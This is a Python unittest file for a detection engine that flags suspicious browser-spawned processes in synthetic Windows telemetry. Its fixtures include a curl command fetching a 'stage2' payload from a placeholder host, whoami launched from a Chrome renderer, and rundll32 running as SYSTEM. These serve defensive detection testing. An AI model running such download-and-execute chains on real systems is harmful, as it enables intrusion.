"""Tests for Module C — Configurable Detection Engine."""
from __future__ import annotations

import json
from pathlib import Path
from tempfile import TemporaryDirectory
import unittest

from src.detection import evaluate_detections, load_detection_rules, time_near
from src.telemetry import ProcessEvent, load_telemetry_file

REPO_ROOT = Path(__file__).resolve().parent.parent
RULES_PATH = REPO_ROOT / "config" / "detection_rules.json"
FIXTURES_DIR = REPO_ROOT / "fixtures"


class DetectionEngineTests(unittest.TestCase):
    def setUp(self) -> None:
        self.rules_cfg = load_detection_rules(RULES_PATH)

    def _make_event(
        self,
        image: str = r"C:\Windows\System32\cmd.exe",
        parent_image: str = r"C:\Program Files\Google\Chrome\Application\chrome.exe",
        cmd: str = "cmd.exe /c echo test",
        parent_cmd: str = r'"C:\Program Files\Google\Chrome\Application\chrome.exe"',
        guid: str = "{A}",
        parent_guid: str = "{ROOT}",
        ts: str = "2026-09-02T12:00:00Z",
        user: str = r"LAB\Analyst",
        il: str = "Medium",
    ) -> ProcessEvent:
        return ProcessEvent(
            event_id=1,
            timestamp_utc=ts,
            computer="LAB-HOST",
            image=image,
            parent_image=parent_image,
            command_line=cmd,
            parent_command_line=parent_cmd,
            process_guid=guid,
            parent_process_guid=parent_guid,
            user=user,
            integrity_level=il,
        )

    def test_benign_events_produce_zero_alerts(self) -> None:
        benign = [
            self._make_event(
                image=r"C:\Windows\System32\notepad.exe",
                parent_image=r"C:\Windows\explorer.exe",
            ),
            self._make_event(
                image=r"C:\Program Files\Google\Chrome\Application\chrome.exe",
                cmd="chrome.exe --type=renderer",
                parent_cmd="chrome.exe",
                il="Untrusted",
            ),
            self._make_event(
                image=r"C:\Program Files (x86)\Google\Update\GoogleUpdate.exe",
                user=r"NT AUTHORITY\SYSTEM",
                il="System",
            ),
        ]
        self.assertEqual(evaluate_detections(benign, self.rules_cfg), [])

    def test_browser_shell_and_descendant_guid_correlation(self) -> None:
        shell = self._make_event(guid="{SHELL-1}", ts="2026-09-02T12:00:00Z")
        downloader = self._make_event(
            image=r"C:\Windows\System32\curl.exe",
            parent_image=r"C:\Windows\System32\cmd.exe",
            cmd="curl.exe https://example.invalid/stage2",
            guid="{CURL-1}",
            parent_guid="{SHELL-1}",
            ts="2026-09-02T12:00:15Z",
        )
        findings = evaluate_detections([shell, downloader], self.rules_cfg)
        bm001 = [f for f in findings if f.rule_id == "BM-DET-001"]
        self.assertEqual(len(bm001), 1)
        self.assertEqual(bm001[0].confidence, "high")
        self.assertIn("{CURL-1}", bm001[0].correlated_guids)
        self.assertFalse(bm001[0].cve_exploitation_proven)

    def test_time_near_rejects_reverse_or_expired_timestamps(self) -> None:
        parent = self._make_event(ts="2026-09-02T12:05:00Z")
        earlier = self._make_event(ts="2026-09-02T12:04:59Z")
        too_late = self._make_event(ts="2026-09-02T12:10:01Z")
        within = self._make_event(ts="2026-09-02T12:06:30Z")
        self.assertFalse(time_near(parent, earlier, max_seconds=120))
        self.assertFalse(time_near(parent, too_late, max_seconds=120))
        self.assertTrue(time_near(parent, within, max_seconds=120))

    def test_renderer_parent_sandbox_escape_signal(self) -> None:
        ev = self._make_event(
            image=r"C:\Windows\System32\whoami.exe",
            cmd="whoami.exe",
            parent_cmd=r'"chrome.exe" --type=renderer --lang=en-US',
        )
        findings = evaluate_detections([ev], self.rules_cfg)
        rule_ids = {f.rule_id for f in findings}
        self.assertIn("BM-DET-003", rule_ids)

    def test_elevated_system_browser_child_rule(self) -> None:
        ev = self._make_event(
            image=r"C:\Windows\System32\rundll32.exe",
            user=r"NT AUTHORITY\SYSTEM",
            il="System",
        )
        findings = evaluate_detections([ev], self.rules_cfg)
        bm004 = [f for f in findings if f.rule_id == "BM-DET-004"]
        self.assertEqual(len(bm004), 1)
        self.assertEqual(bm004[0].severity, "critical")

    def test_synthetic_json_and_xml_fixtures_end_to_end(self) -> None:
        json_events = load_telemetry_file(FIXTURES_DIR / "synthetic_events.json")
        xml_events = load_telemetry_file(FIXTURES_DIR / "synthetic_events.xml")
        findings = evaluate_detections(json_events + xml_events, self.rules_cfg)
        triggered_rules = {f.rule_id for f in findings}
        self.assertEqual(triggered_rules, {"BM-DET-001", "BM-DET-002", "BM-DET-003", "BM-DET-004"})

    def test_invalid_rule_schema_rejected(self) -> None:
        with TemporaryDirectory() as tmp:
            bad_cfg = Path(tmp) / "bad_rules.json"
            bad_cfg.write_text(
                json.dumps({"rules": [{"id": "X1", "name": "Bad", "severity": "extreme", "confidence": "high"}]}),
                encoding="utf-8",
            )
            with self.assertRaises(ValueError):
                load_detection_rules(bad_cfg)


if __name__ == "__main__":
    unittest.main()
